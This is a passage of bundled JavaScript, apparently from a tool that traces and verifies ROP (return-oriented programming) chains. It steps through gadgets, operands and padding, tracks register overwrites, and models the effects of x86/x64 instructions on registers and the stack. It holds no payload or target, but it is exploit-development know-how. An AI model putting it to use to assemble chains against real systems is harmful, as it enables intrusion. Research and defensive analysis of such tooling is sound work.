            const writes2 = (_c = registerWrites.get(match[1])) != null ? _c : [];
            writes2.push(i);
            registerWrites.set(match[1], writes2);
          }
        }
        trace.push({
          stepIndex: i,
          espOffset,
          dwordHex: dword,
          action: `GADGET: ${instrText}`,
          kind: "gadget",
          registersAfter: cloneRegs(regs),
          sideEffects,
          notes: gap ? [gap] : []
        });
        for (let p = 0; p < consumed; p++) {
          const opIdx = i + 1 + p;
          if (opIdx < steps.length) {
            trace.push({
              stepIndex: opIdx,
              espOffset: opIdx * ps,
              dwordHex: stepWordHex(steps[opIdx], ps),
              action: `POP operand for: ${step.comment}`,
              kind: "pop-operand",
              registersAfter: cloneRegs(regs),
              sideEffects: [],
              notes: [steps[opIdx].comment]
            });
          }
        }
        const lastInstr = gadget.instructions[gadget.instructions.length - 1];
        if ((lastInstr == null ? void 0 : lastInstr.mnemonic) === "ret" && lastInstr.operands.length > 0) {
          const retN = parseInt(lastInstr.operands[0].replace(/^0x/i, ""), 16);
          if (retN > 0) {
            const padCount = Math.floor(retN / ps);
            for (let p = 0; p < padCount; p++) {
              const padIdx = i + 1 + consumed + p;
              if (padIdx < steps.length) {
                trace.push({
                  stepIndex: padIdx,
                  espOffset: padIdx * ps,
                  dwordHex: stepWordHex(steps[padIdx], ps),
                  action: `PADDING (ret ${retN} skip)`,
                  kind: "padding",
                  registersAfter: cloneRegs(regs),
                  sideEffects: [],
                  notes: []
                });
              }
            }
            i += 1 + consumed + padCount;
            continue;
          }
        }
        i += 1 + consumed;
        continue;
      }
      const isPadding = step.comment.startsWith("padding (ret ");
      trace.push({
        stepIndex: i,
        espOffset,
        dwordHex: dword,
        action: isPadding ? `PADDING: ${step.comment}` : `VALUE: ${step.comment}`,
        kind: isPadding ? "padding" : "frame-value",
        registersAfter: cloneRegs(regs),
        sideEffects: [],
        notes: []
      });
      i++;
    }
    const clobbers = [];
    for (const [reg, writes2] of registerWrites) {
      if (writes2.length > 1) {
        clobbers.push(`${reg} set ${writes2.length} times (steps ${writes2.join(", ")}) \u2014 verify intended value survives to use`);
      }
    }
    assumptions.push("Trace assumes linear execution: no conditional branches taken");
    assumptions.push("Register state before chain entry is unknown (shown as '?')");
    if (steps.some((s) => s.kind === "gadget" && s.address !== void 0 && !lookupGadgetByAddress(corpus, s.address))) {
      assumptions.push("Some gadget addresses not found in corpus \u2014 trace may be incomplete");
    }
    if (semanticGaps.length > 0) {
      assumptions.push(`${semanticGaps.length} gadget(s) not fully modeled by the semantic engine \u2014 hand-trace may be optimistic (see semanticGaps)`);
    }
    return {
      available: true,
      trace,
      finalRegisters: cloneRegs(regs),
      registerClobbers: clobbers,
      assumptions,
      semanticGaps
    };
  }
  function verifyChain(input) {
    return {
      static: analyzeStatic(input),
      runtime: analyzeRuntime(input)
    };
  }
  function parseManualChain(input, pointerSize = 4) {
    const tokens = input.trim().split(/\s+/).filter((t) => t.length > 0);
    const hexDigits = pointerSize === 8 ? 16 : 8;
    const word = pointerSize === 8 ? "QWORD" : "DWORD";
    const tokenRe = new RegExp(`^[0-9a-fA-F]{1,${hexDigits}}$`);
    return tokens.map((token, i) => {
      const cleaned = token.replace(/^0x/i, "");
      if (tokenRe.test(cleaned)) {
        const big = BigInt(`0x${cleaned}`);
        const low = Number(big & BigInt(4294967295));
        return pointerSize === 8 ? { kind: "value", value: low, valueBig: big, comment: `${word} ${i}` } : { kind: "value", value: low, comment: `${word} ${i}` };
      }
      return { kind: "value", placeholder: token, comment: `${word} ${i} (unresolved)` };
    });
  }

  // src/rop/proof/types.ts
  var PROOF_RECORD_SCHEMA_VERSION = "v1";

  // src/semantics/types.ts
  var SEMANTIC_SCHEMA_VERSION = "v1";

  // src/semantics/instruction-semantics.ts
  var activeArch = "x86";
  function stackPointer2() {
    return activeArch === "x64" ? "rsp" : "esp";
  }
  function basePointer() {
    return activeArch === "x64" ? "rbp" : "ebp";
  }
  function wordSize() {
    return activeArch === "x64" ? 8 : 4;
  }
  function makeSet(exact = [], conservative = [], unknown = false) {
    return {
      exact: new Set(exact),
      conservative: new Set(conservative),
      unknown
    };
  }
  function confidenceForSet(set) {
    if (set.unknown) {
      return "UNKNOWN";
    }
    if (set.conservative.size > 0) {
      return "CONSERVATIVE";
    }
    return "EXACT";
  }
  function makeField(exact = [], conservative = [], unknown = false, evidence = []) {
    const values = makeSet(exact, conservative, unknown);
    return {
      values,
      confidence: confidenceForSet(values),
      evidence
    };
  }
  function parseOperand(text) {
    const normalized = text.trim().toLowerCase();
    if (!normalized) {
      return { kind: "unknown", text: normalized };
    }
    const register2 = registerOperand(normalized, activeArch);
    if (register2) {
      return { kind: "register", text: normalized, register: register2 };
    }
    if (/^-?(?:0x[0-9a-f]+|\d+)$/.test(normalized)) {
      return { kind: "immediate", text: normalized };
    }
    if (normalized.includes("[") || normalized.includes("]")) {
      return { kind: "memory", text: normalized };
    }
    return { kind: "unknown", text: normalized };
  }
  function memoryRegisters(text) {
    return registersInMemoryExpression(text, activeArch);
  }
  function isRegisterOperand(operand) {
    return operand.kind === "register" && operand.register !== void 0;
  }
  function sameRegisterOperands(instruction) {
    if (instruction.operands.length !== 2) {
      return void 0;
    }
    const left = parseOperand(instruction.operands[0]);
    const right = parseOperand(instruction.operands[1]);
    if (!isRegisterOperand(left) || !isRegisterOperand(right)) {
      return void 0;
    }
    if (left.register !== right.register) {
      return void 0;
    }
    return left.register;
  }
  function immediateOperand(instruction) {
    if (instruction.operands.length === 0) {
      return void 0;
    }
    const operand = parseOperand(instruction.operands[instruction.operands.length - 1]);
    if (operand.kind !== "immediate") {
      return void 0;
    }
    const raw = operand.text;
    if (raw.startsWith("0x")) {
      return Number.parseInt(raw.slice(2), 16) >>> 0;
    }
    const parsed = Number.parseInt(raw, 10);
    return Number.isFinite(parsed) ? parsed >>> 0 : void 0;
  }
  function parseImmediateValue(text) {
    const raw = text.trim().toLowerCase();
    if (/^-?0x[0-9a-f]+$/.test(raw)) {
      const negative = raw.startsWith("-");
      const hex4 = negative ? raw.slice(3) : raw.slice(2);
      const parsed = Number.parseInt(hex4, 16);
      if (!Number.isFinite(parsed)) {
        return void 0;
      }
      const value = negative ? -parsed : parsed;
      return value | 0;
    }
    if (/^-?\d+$/.test(raw)) {
      const parsed = Number.parseInt(raw, 10);
      return Number.isFinite(parsed) ? parsed | 0 : void 0;
    }
    return void 0;
  }
  function constantOffset(value) {
    return { kind: "constant", value };
  }
  function selfPlus(value) {
    return { kind: "affine", base: "self", offset: constantOffset(value) };
  }
  function registerExpr(register2, offset = 0) {
    return { kind: "affine", base: register2, offset: constantOffset(offset) };
  }
  function constantExpr(value) {
    return { kind: "constant", value };
  }
  function unknownExpr() {
    return { kind: "unknown" };
  }
  function memoryExpr(address, width) {
    return __spreadValues({ kind: "memory", address, confidence: "EXACT" }, width === void 0 ? {} : { width });
  }
  function isX64DwordRegister(operand) {
    return activeArch === "x64" && /^(?:e(?:ax|bx|cx|dx|si|di|bp|sp)|r(?:8|9|1[0-5])d)$/.test(operand.trim().toLowerCase());
  }
  function memoryAddressExpression(text) {
    const match = text.toLowerCase().match(/\[\s*([a-z][a-z0-9]{1,3})(?:\s*([+-])\s*(0x[0-9a-f]+|\d+))?\s*\]/);
    if (!match) {
      return void 0;
    }
    const register2 = registerOperand(match[1], activeArch);
    if (!register2) {
      return void 0;
    }
    const rawOffset = match[3] === void 0 ? 0 : parseImmediateValue(match[3]);
    if (rawOffset === void 0) {
      return void 0;
    }
    const offset = match[2] === "-" ? -rawOffset : rawOffset;
    return registerExpr(register2, offset);
  }
  function stackDeltaForRegisterImmediate(register2, delta) {
    return register2 === stackPointer2() && delta !== void 0 ? { exact: [delta] } : void 0;
  }
  function unsupported(instruction) {
    const text = canonicalizeInstruction(instruction);
    const unknownField = () => makeField([], [], true, [text]);
    return {
      schemaVersion: SEMANTIC_SCHEMA_VERSION,
      instructionIndex: -1,
      instruction,
      reads: unknownField(),
      writes: unknownField(),
      stackDelta: unknownField(),
      flags: unknownField(),
      memoryReads: unknownField(),
      memoryWrites: unknownField(),
      flowEffects: unknownField(),
      registerEffects: {},
      registerEffectsUnknown: true,
      evidence: [`unsupported instruction: ${text}`],
      supported: false
    };
  }
  var RULES = [
    {
      name: "pop-reg",
      match: (instruction) => instruction.mnemonic === "pop" && instruction.operands.length === 1,
      evaluate: (instruction) => {
        const operand = parseOperand(instruction.operands[0]);
        if (!isRegisterOperand(operand)) {
          return {};
        }
        const sp = stackPointer2();
        const word = wordSize();
        const popsSp = operand.register === sp;
        return {
          reads: [sp],
          writes: [operand.register],
          stackDelta: popsSp ? { unknown: true } : { exact: [word] },
          memoryReads: [`[${sp}]`],
          flowEffects: [],
          registerEffects: popsSp ? { [sp]: unknownExpr() } : {
            [operand.register]: memoryExpr(registerExpr(sp)),
            [sp]: selfPlus(word)
          },
          evidence: [`POP ${operand.register} reads stack and writes ${operand.register}`]
        };
      }
    },
    {
      name: "push-reg",
      match: (instruction) => instruction.mnemonic === "push" && instruction.operands.length === 1,
      evaluate: (instruction) => {
        const operand = parseOperand(instruction.operands[0]);
        if (!isRegisterOperand(operand)) {
          return {};
        }
        const sp = stackPointer2();
        const word = wordSize();
        return {
          reads: [operand.register, sp],
          writes: [sp],
          stackDelta: { exact: [-word] },
          memoryWrites: [`[${sp}]`],
          registerEffects: { [sp]: selfPlus(-word) },
          evidence: [`PUSH ${operand.register} decrements stack pointer`]
        };
      }
    },
    {
      name: "push-imm",
      match: (instruction) => instruction.mnemonic === "push" && instruction.operands.length === 1,
      evaluate: (instruction) => {
        const operand = parseOperand(instruction.operands[0]);
        if (operand.kind !== "immediate") return {};
        const sp = stackPointer2();
        const word = wordSize();
        return {
          reads: [sp],
          writes: [sp],
          stackDelta: { exact: [-word] },
          memoryWrites: [`[${sp}]`],
          registerEffects: { [sp]: selfPlus(-word) },
          evidence: [`PUSH ${operand.text} decrements stack pointer`]
        };
      }
    },
    {
      name: "ret",
      match: (instruction) => instruction.mnemonic === "ret",
      evaluate: (instruction) => {
        const sp = stackPointer2();
        const word = wordSize();
        const imm = immediateOperand(instruction);
        const delta = imm === void 0 ? word : word + imm;
        const evidence = imm === void 0 ? ["RET pops return address"] : [`RET ${imm} adjusts stack by ${delta}`];
        return {
          reads: [sp],
          writes: [sp],
          stackDelta: { exact: [delta] },
          flowEffects: ["RETURN"],
          registerEffects: { [sp]: selfPlus(delta) },
          evidence
        };
      }
    },
    {
      name: "mov-reg-reg",
      match: (instruction) => instruction.mnemonic === "mov" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const left = parseOperand(instruction.operands[0]);
        const right = parseOperand(instruction.operands[1]);
        if (!isRegisterOperand(left) || !isRegisterOperand(right)) {
          return {};
        }
        return {
          reads: [right.register],
          writes: [left.register],
          registerEffects: { [left.register]: registerExpr(right.register) },
          evidence: [`MOV ${left.register}, ${right.register}`]
        };
      }
    },
    {
      name: "mov-reg-imm",
      match: (instruction) => instruction.mnemonic === "mov" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const left = parseOperand(instruction.operands[0]);
        const right = parseOperand(instruction.operands[1]);
        const value = immediateOperand(instruction);
        if (!isRegisterOperand(left) || right.kind !== "immediate" || value === void 0) return {};
        return {
          writes: [left.register],
          registerEffects: { [left.register]: constantExpr(value) },
          evidence: [`MOV ${left.register}, ${right.text}`]
        };
      }
    },
    {
      name: "mov-byte-mem-reg",
      match: (instruction) => instruction.mnemonic === "mov" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const left = parseOperand(instruction.operands[0]);
        const right = instruction.operands[1].trim().toLowerCase();
        const source = byteRegisterParent(right, activeArch);
        if (left.kind !== "memory" || !/^byte(?: ptr)?\s+\[/.test(left.text) || !source) return {};
        const addressRegisters = memoryRegisters(left.text);
        return {
          reads: [source, ...addressRegisters],
          writes: addressRegisters[0] === stackPointer2() ? [stackPointer2()] : [],
          memoryWrites: [left.text],
          evidence: [`MOV ${left.text}, ${right}`]
        };
      }
    },
    {
      name: "mov-byte-reg-mem",
      match: (instruction) => instruction.mnemonic === "mov" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const destination = instruction.operands[0].trim().toLowerCase();
        const parent2 = byteRegisterParent(destination, activeArch);
        const right = parseOperand(instruction.operands[1]);
        if (!parent2 || right.kind !== "memory" || !/^byte(?: ptr)?\s+\[/.test(right.text)) return {};
        return {
          reads: [parent2, ...memoryRegisters(right.text)],
          writes: [parent2],
          memoryReads: [right.text],
          registerEffects: { [parent2]: unknownExpr() },
          evidence: [`MOV ${destination}, ${right.text}`]
        };
      }
    },
    {
      name: "mov-reg-mem",
      match: (instruction) => instruction.mnemonic === "mov" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const left = parseOperand(instruction.operands[0]);
        const right = parseOperand(instruction.operands[1]);
        if (!isRegisterOperand(left) || right.kind !== "memory") {
          return {};
        }
        const addressRegisters = memoryRegisters(right.text);
        const address = memoryAddressExpression(right.text);
        return {
          reads: addressRegisters,
          writes: [left.register],
          memoryReads: [right.text],
          registerEffects: { [left.register]: address ? memoryExpr(address, isX64DwordRegister(instruction.operands[0]) ? 4 : void 0) : unknownExpr() },
          evidence: [`MOV ${left.register}, ${right.text}`]
        };
      }
    },
    {
      name: "mov-mem-reg",
      match: (instruction) => instruction.mnemonic === "mov" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const left = parseOperand(instruction.operands[0]);
        const right = parseOperand(instruction.operands[1]);
        if (left.kind !== "memory" || !isRegisterOperand(right)) {
          return {};
        }
        const addressRegisters = memoryRegisters(left.text);
        const base = addressRegisters[0];
        return {
          reads: [right.register, ...addressRegisters],
          writes: base === stackPointer2() ? [stackPointer2()] : [],
          memoryWrites: [left.text],
          evidence: [`MOV ${left.text}, ${right.register}`]
        };
      }
    },
    {
      name: "xor-reg-reg",
      match: (instruction) => instruction.mnemonic === "xor" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const reg = sameRegisterOperands(instruction);
        if (!reg) {
          return {};
        }
        return {
          reads: [reg],
          writes: [reg],
          registerEffects: { [reg]: constantExpr(0) },
          evidence: [`XOR ${reg}, ${reg} zeros register`]
        };
      }
    },
    {
      name: "add-reg-reg",
      match: (instruction) => instruction.mnemonic === "add" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const left = parseOperand(instruction.operands[0]);
        const right = parseOperand(instruction.operands[1]);
        if (!isRegisterOperand(left) || !isRegisterOperand(right)) {
          return {};
        }
        return {
          reads: [left.register, right.register],
          writes: [left.register],
          registerEffects: { [left.register]: { kind: "affine", base: "self", offset: { kind: "register", register: right.register } } },
          evidence: [`ADD ${left.register}, ${right.register}`]
        };
      }
    },
    {
      name: "add-reg-imm",
      match: (instruction) => instruction.mnemonic === "add" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const left = parseOperand(instruction.operands[0]);
        const right = parseOperand(instruction.operands[1]);
        if (!isRegisterOperand(left) || right.kind !== "immediate") {
          return {};
        }
        const imm = parseImmediateValue(right.text);
        return {
          reads: [left.register],
          writes: [left.register],
          stackDelta: stackDeltaForRegisterImmediate(left.register, imm),
          registerEffects: { [left.register]: imm === void 0 ? unknownExpr() : selfPlus(imm) },
          evidence: [`ADD ${left.register}, ${right.text}`]
        };
      }
    },
    {
      name: "sub-reg-reg",
      match: (instruction) => instruction.mnemonic === "sub" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const left = parseOperand(instruction.operands[0]);
        const right = parseOperand(instruction.operands[1]);
        if (!isRegisterOperand(left) || !isRegisterOperand(right)) {
          return {};
        }
        return {
          reads: [left.register, right.register],
          writes: [left.register],
          registerEffects: { [left.register]: unknownExpr() },
          evidence: [`SUB ${left.register}, ${right.register}`]
        };
      }
    },
    {
      name: "sub-reg-imm",
      match: (instruction) => instruction.mnemonic === "sub" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const left = parseOperand(instruction.operands[0]);
        const right = parseOperand(instruction.operands[1]);
        if (!isRegisterOperand(left) || right.kind !== "immediate") {
          return {};
        }
        const imm = parseImmediateValue(right.text);
        return {
          reads: [left.register],
          writes: [left.register],
          stackDelta: stackDeltaForRegisterImmediate(left.register, imm === void 0 ? void 0 : -imm),
          registerEffects: { [left.register]: imm === void 0 ? unknownExpr() : selfPlus(-imm) },
          evidence: [`SUB ${left.register}, ${right.text}`]
        };
      }
    },
    {
      name: "neg-reg",
      match: (instruction) => instruction.mnemonic === "neg" && instruction.operands.length === 1,
      evaluate: (instruction) => {
        const operand = parseOperand(instruction.operands[0]);
        if (!isRegisterOperand(operand)) {
          return {};
        }
        return {
          reads: [operand.register],
          writes: [operand.register],
          registerEffects: { [operand.register]: unknownExpr() },
          evidence: [`NEG ${operand.register}`]
        };
      }
    },
    {
      name: "not-reg",
      match: (instruction) => instruction.mnemonic === "not" && instruction.operands.length === 1,
      evaluate: (instruction) => {
        const operand = parseOperand(instruction.operands[0]);
        if (!isRegisterOperand(operand)) {
          return {};
        }
        return {
          reads: [operand.register],
          writes: [operand.register],
          registerEffects: { [operand.register]: unknownExpr() },
          evidence: [`NOT ${operand.register}`]
        };
      }
    },
    {
      name: "or-reg-reg",
      match: (instruction) => instruction.mnemonic === "or" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const left = parseOperand(instruction.operands[0]);
        const right = parseOperand(instruction.operands[1]);
        if (!isRegisterOperand(left) || !isRegisterOperand(right)) {
          return {};
        }
        return {
          reads: [left.register, right.register],
          writes: [left.register],
          registerEffects: { [left.register]: unknownExpr() },
          evidence: [`OR ${left.register}, ${right.register}`]
        };
      }
    },
    {
      name: "or-reg-imm",
      match: (instruction) => instruction.mnemonic === "or" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const left = parseOperand(instruction.operands[0]);
        const right = parseOperand(instruction.operands[1]);
        if (!isRegisterOperand(left) || right.kind !== "immediate") {
          return {};
        }
        return {
          reads: [left.register],
          writes: [left.register],
          registerEffects: { [left.register]: unknownExpr() },
          evidence: [`OR ${left.register}, ${right.text}`]
        };
      }
    },
    {
      name: "and-reg-reg",
      match: (instruction) => instruction.mnemonic === "and" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const left = parseOperand(instruction.operands[0]);
        const right = parseOperand(instruction.operands[1]);
        if (!isRegisterOperand(left) || !isRegisterOperand(right)) {
          return {};
        }
        return {
          reads: [left.register, right.register],
          writes: [left.register],
          registerEffects: { [left.register]: unknownExpr() },
          evidence: [`AND ${left.register}, ${right.register}`]
        };
      }
    },
    {
      name: "and-reg-imm",
      match: (instruction) => instruction.mnemonic === "and" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const left = parseOperand(instruction.operands[0]);
        const right = parseOperand(instruction.operands[1]);
        if (!isRegisterOperand(left) || right.kind !== "immediate") {
          return {};
        }
        return {
          reads: [left.register],
          writes: [left.register],
          registerEffects: { [left.register]: unknownExpr() },
          evidence: [`AND ${left.register}, ${right.text}`]
        };
      }
    },
    {
      name: "adc-reg-reg",
      match: (instruction) => instruction.mnemonic === "adc" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const left = parseOperand(instruction.operands[0]);
        const right = parseOperand(instruction.operands[1]);
        if (!isRegisterOperand(left) || !isRegisterOperand(right)) {
          return {};
        }
        return {
          reads: [left.register, right.register],
          writes: [left.register],
          registerEffects: { [left.register]: unknownExpr() },
          evidence: [`ADC ${left.register}, ${right.register}`]
        };
      }
    },
    {
      name: "adc-reg-imm",
      match: (instruction) => instruction.mnemonic === "adc" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const left = parseOperand(instruction.operands[0]);
        const right = parseOperand(instruction.operands[1]);
        if (!isRegisterOperand(left) || right.kind !== "immediate") {
          return {};
        }
        return {
          reads: [left.register],
          writes: [left.register],
          registerEffects: { [left.register]: unknownExpr() },
          evidence: [`ADC ${left.register}, ${right.text}`]
        };
      }
    },
    {
      name: "sbb-reg-reg",
      match: (instruction) => instruction.mnemonic === "sbb" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const left = parseOperand(instruction.operands[0]);
        const right = parseOperand(instruction.operands[1]);
        if (!isRegisterOperand(left) || !isRegisterOperand(right)) {
          return {};
        }
        return {
          reads: [left.register, right.register],
          writes: [left.register],
          registerEffects: { [left.register]: unknownExpr() },
          evidence: [`SBB ${left.register}, ${right.register}`]
        };
      }
    },
    {
      name: "sbb-reg-imm",
      match: (instruction) => instruction.mnemonic === "sbb" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const left = parseOperand(instruction.operands[0]);
        const right = parseOperand(instruction.operands[1]);
        if (!isRegisterOperand(left) || right.kind !== "immediate") {
          return {};
        }
        return {
          reads: [left.register],
          writes: [left.register],
          registerEffects: { [left.register]: unknownExpr() },
          evidence: [`SBB ${left.register}, ${right.text}`]
        };
      }
    },
    {
      name: "inc-reg",
      match: (instruction) => instruction.mnemonic === "inc" && instruction.operands.length === 1,
      evaluate: (instruction) => {
        const operand = parseOperand(instruction.operands[0]);
        if (!isRegisterOperand(operand)) {
          return {};
        }
        return {
          reads: [operand.register],
          writes: [operand.register],
          registerEffects: { [operand.register]: selfPlus(1) },
          evidence: [`INC ${operand.register}`]
        };
      }
    },
    {
      name: "dec-reg",
      match: (instruction) => instruction.mnemonic === "dec" && instruction.operands.length === 1,
      evaluate: (instruction) => {
        const operand = parseOperand(instruction.operands[0]);
        if (!isRegisterOperand(operand)) {
          return {};
        }
        return {
          reads: [operand.register],
          writes: [operand.register],
          registerEffects: { [operand.register]: selfPlus(-1) },
          evidence: [`DEC ${operand.register}`]
        };
      }
    },
    {
      name: "xchg-reg-reg",
      match: (instruction) => instruction.mnemonic === "xchg" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const left = parseOperand(instruction.operands[0]);
        const right = parseOperand(instruction.operands[1]);
        if (!isRegisterOperand(left) || !isRegisterOperand(right)) {
          return {};
        }
        return {
          reads: [left.register, right.register],
          writes: [left.register, right.register],
          registerEffects: {
            [left.register]: registerExpr(right.register),
            [right.register]: registerExpr(left.register)
          },
          evidence: [`XCHG ${left.register}, ${right.register}`]
        };
      }
    },
    {
      name: "xchg-reg-memory",
      match: (instruction) => instruction.mnemonic === "xchg" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const left = parseOperand(instruction.operands[0]);
        const right = parseOperand(instruction.operands[1]);
        const memory = left.kind === "memory" ? left : right.kind === "memory" ? right : void 0;
        const register2 = isRegisterOperand(left) ? left : isRegisterOperand(right) ? right : void 0;
        if (!memory || !register2) return {};
        const addressRegisters = memoryRegisters(memory.text);
        return {
          reads: [...addressRegisters, register2.register],
          writes: [register2.register],
          memoryReads: [memory.text],
          memoryWrites: [memory.text],
          registerEffects: { [register2.register]: unknownExpr() },
          evidence: [`XCHG ${left.text}, ${right.text}`]
        };
      }
    },
    {
      name: "lea-reg-mem",
      match: (instruction) => instruction.mnemonic === "lea" && instruction.operands.length === 2,
      evaluate: (instruction) => {
        const left = parseOperand(instruction.operands[0]);
        const right = parseOperand(instruction.operands[1]);
        if (!isRegisterOperand(left) || right.kind !== "memory") {
          return {};
        }
        const address = memoryAddressExpression(right.text);
        const addressRegisters = memoryRegisters(right.text);
        return {
          reads: addressRegisters,
          writes: [left.register],
          // The current affine transform domain proves base+constant forms.
          // Indexed/scaled SIB forms retain exact dependencies but deliberately
          // become unknown instead of being misrepresented as a simple affine
          // address.
          registerEffects: { [left.register]: address != null ? address : unknownExpr() },
          evidence: [`LEA ${left.register}, ${right.text}`]
        };
      }
    },
    {
      name: "leave",
      match: (instruction) => instruction.mnemonic === "leave",
      evaluate: () => {
        const sp = stackPointer2();
        const bp = basePointer();
        const word = wordSize();
        return {
          reads: [bp, sp],
          writes: [sp, bp],
          stackDelta: { conservative: [word] },
          memoryReads: [`[${bp}]`],
          registerEffects: {
            [sp]: registerExpr(bp, word),
            [bp]: memoryExpr(registerExpr(bp))
          },
          evidence: ["LEAVE restores frame and pops saved base pointer"]
        };
      }
    },
    {
      name: "call",
      match: (instruction) => instruction.mnemonic === "call" && instruction.operands.length >= 1,
      evaluate: (instruction) => {
        const operand = parseOperand(instruction.operands[0]);
        const addressRegisters = operand.kind === "memory" ? memoryRegisters(operand.text) : [];
        const sp = stackPointer2();
        const word = wordSize();
        return {
          reads: operand.kind === "register" ? [operand.register] : addressRegisters,
          writes: [sp],
          stackDelta: { exact: [-word] },
          memoryReads: operand.kind === "memory" ? [operand.text] : [],
          flowEffects: ["CALL"],
          registerEffects: { [sp]: selfPlus(-word) },
          evidence: [`CALL ${instruction.operands.join(", ")}`]
        };
      }
    },
    {
      name: "jmp",
      match: (instruction) => instruction.mnemonic === "jmp" && instruction.operands.length >= 1,
      evaluate: (instruction) => {
        const operand = parseOperand(instruction.operands[0]);
        const addressRegisters = operand.kind === "memory" ? memoryRegisters(operand.text) : [];
        return {
          reads: operand.kind === "register" ? [operand.register] : addressRegisters,
          memoryReads: operand.kind === "memory" ? [operand.text] : [],
          flowEffects: ["JUMP"],
          evidence: [`JMP ${instruction.operands.join(", ")}`]
        };
      }
    },
    {
      name: "nop",
      match: (instruction) => instruction.mnemonic === "nop",
      evaluate: () => ({
        evidence: ["NOP has no semantic side effects"]
      })
    }
  ];
  function buildSemanticField(values, evidence = []) {
    var _a, _b, _c;
    return makeField((_a = values == null ? void 0 : values.exact) != null ? _a : [], (_b = values == null ? void 0 : values.conservative) != null ? _b : [], (_c = values == null ? void 0 : values.unknown) != null ? _c : false, evidence);
  }
  function fromRuleResult(instruction, index, result3, supported) {
    var _a, _b;
    const registerEffects = __spreadValues({}, result3.registerEffects);
    if (activeArch === "x64") {
      for (const operand of instruction.operands) {
        if (!isX64DwordRegister(operand)) continue;
        const register2 = registerOperand(operand, activeArch);
        if (!register2 || !((_a = result3.writes) == null ? void 0 : _a.includes(register2))) continue;
        const effect = registerEffects[register2];
        if ((effect == null ? void 0 : effect.kind) !== "constant" && !((effect == null ? void 0 : effect.kind) === "memory" && effect.width === 4)) {
          registerEffects[register2] = unknownExpr();
        }
      }
    }
    return {
      schemaVersion: SEMANTIC_SCHEMA_VERSION,
      instructionIndex: index,
      instruction,
      reads: buildSemanticField({ exact: result3.reads }, result3.evidence),
      writes: buildSemanticField({ exact: result3.writes }, result3.evidence),
      stackDelta: buildSemanticField(result3.stackDelta, result3.evidence),
      flags: buildSemanticField(result3.flags, result3.evidence),
      memoryReads: buildSemanticField({ exact: result3.memoryReads }, result3.evidence),
      memoryWrites: buildSemanticField({ exact: result3.memoryWrites }, result3.evidence),
      flowEffects: buildSemanticField({ exact: result3.flowEffects }, result3.evidence),
      registerEffects,
      registerEffectsUnknown: false,
      evidence: (_b = result3.evidence) != null ? _b : [],
      supported
    };
  }
  function analyzeInstruction(instruction, index, arch = "x86") {
    activeArch = arch;
    for (const rule of RULES) {
      if (!rule.match(instruction)) {
        continue;
      }
      const result3 = rule.evaluate(instruction);
      const supported = Object.values(result3).some((value) => Array.isArray(value) ? value.length > 0 : value !== void 0);
      if (!supported) {
        continue;
      }
      return fromRuleResult(instruction, index, result3, true);
    }
    const fallback = unsupported(instruction);
    return __spreadProps(__spreadValues({}, fallback), {
      instructionIndex: index
    });
  }

  // src/semantics/compose.ts
  function makeSet2(exact = [], conservative = [], unknown = false) {
    return {
      exact: new Set(exact),
      conservative: new Set(conservative),
      unknown
    };
  }
  function confidenceForSet2(set) {
    if (set.unknown) {
      return "UNKNOWN";
    }
    if (set.conservative.size > 0) {
      return "CONSERVATIVE";
    }
    return "EXACT";
  }
  function makeField2(exact = [], conservative = [], unknown = false, evidence = []) {
    const values = makeSet2(exact, conservative, unknown);
    return { values, confidence: confidenceForSet2(values), evidence };
  }
  function mergeSet(left, right) {
    return {
      exact: /* @__PURE__ */ new Set([...left.exact, ...right.exact]),
      conservative: /* @__PURE__ */ new Set([...left.conservative, ...right.conservative]),
      unknown: left.unknown || right.unknown
    };
  }
  function mergeField(left, right) {
    const values = mergeSet(left.values, right.values);
    return {
      values,
      confidence: confidenceForSet2(values),
      evidence: [...left.evidence, ...right.evidence]
    };
  }
  function emptyField() {
    return makeField2();
  }
  function registerIdentity(register2) {
    return { kind: "affine", base: register2, offset: { kind: "constant", value: 0 } };
  }
  function initialRegisterTransforms(arch = "x86") {
    return Object.fromEntries(canonicalRegisters(arch).map((register2) => [register2, registerIdentity(register2)]));
  }
  function unknownExpr2() {
    return { kind: "unknown" };
  }
  function isZeroOffset(offset) {
    return offset.kind === "constant" && offset.value === 0;
  }
  function addOffset(expr, offset) {
    if (offset.kind === "unknown" || expr.kind === "unknown") {
      return unknownExpr2();
    }
    if (isZeroOffset(offset)) {
      return expr;
    }
    if (expr.kind === "constant") {
      return offset.kind === "constant" ? { kind: "constant", value: expr.value + offset.value } : unknownExpr2();
    }
    if (expr.kind !== "affine") {
      return unknownExpr2();
    }
    if (expr.offset.kind !== "constant") {
      return unknownExpr2();
    }
    if (offset.kind === "constant") {
      return {
        kind: "affine",
        base: expr.base,
        offset: { kind: "constant", value: expr.offset.value + offset.value }
      };
    }
    if (expr.offset.value !== 0) {
      return unknownExpr2();
    }
    return {
      kind: "affine",
      base: expr.base,
      offset
    };
  }
  function substituteExpr(expr, state, target) {
    if (expr.kind === "constant" || expr.kind === "unknown") {
      return expr;
    }
    if (expr.kind === "memory") {
      return __spreadValues({
        kind: "memory",
        address: substituteExpr(expr.address, state, target),
        confidence: expr.confidence
      }, expr.width === void 0 ? {} : { width: expr.width });
    }
    const baseExpr = expr.base === "self" ? target ? state[target] : unknownExpr2() : expr.base === "none" ? { kind: "affine", base: "none", offset: { kind: "constant", value: 0 } } : state[expr.base];
    if (!baseExpr) {
      return unknownExpr2();
    }
    return addOffset(baseExpr, expr.offset);
  }
  function aggregateRegisterTransforms(instructionSemantics, arch = "x86") {
